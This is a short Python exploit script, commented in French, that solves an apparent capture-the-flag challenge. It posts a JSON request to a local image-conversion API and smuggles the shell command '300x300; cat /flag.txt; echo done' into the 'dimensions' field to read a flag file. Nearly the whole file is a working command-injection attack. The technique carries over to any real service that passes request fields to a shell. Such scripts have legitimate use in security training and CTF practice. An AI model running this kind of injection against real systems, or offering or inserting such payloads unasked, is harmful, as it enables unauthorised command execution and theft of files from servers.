"""
Script d'exploitation automatisé pour le défi Command Injection (Image Processing Service).
Injecte une commande shell via le paramètre 'dimensions' pour lire le contenu de /flag.txt.
"""
import re
import requests

TARGET_URL = "http://localhost:8080"

def exploit(base_url: str = TARGET_URL):
    print(f"[*] Début de l'exploitation Command Injection sur {base_url}...")

    # Payload d'injection shell : termine la commande echo avec point-virgule et lit /flag.txt
    payload = "300x300; cat /flag.txt; echo done"
    print(f"[*] Payload injecté sur 'dimensions' : {payload}")

    try:
        r = requests.post(f"{base_url}/api/convert", json={
            "filename": "avatar.png",
            "dimensions": payload,
            "quality": "85"
        }, timeout=5)

        data = r.json()
        output = data.get("output", "")
        print(f"[+] Sortie reçue de la commande :\n{output}")

        m = re.search(r"CTF\{[^}]+\}", output)
        if m:
            flag = m.group(0)
            print(f"\n[🏆] Flag extrait avec succès : {flag}")
            return flag
        else:
            print("[-] Flag introuvable dans la sortie.")
            return None
    except Exception as e:
        print(f"[!] Erreur requête : {e}")
        return None

if __name__ == "__main__":
    import sys
    url = sys.argv[1] if len(sys.argv) > 1 else TARGET_URL
    exploit(url)
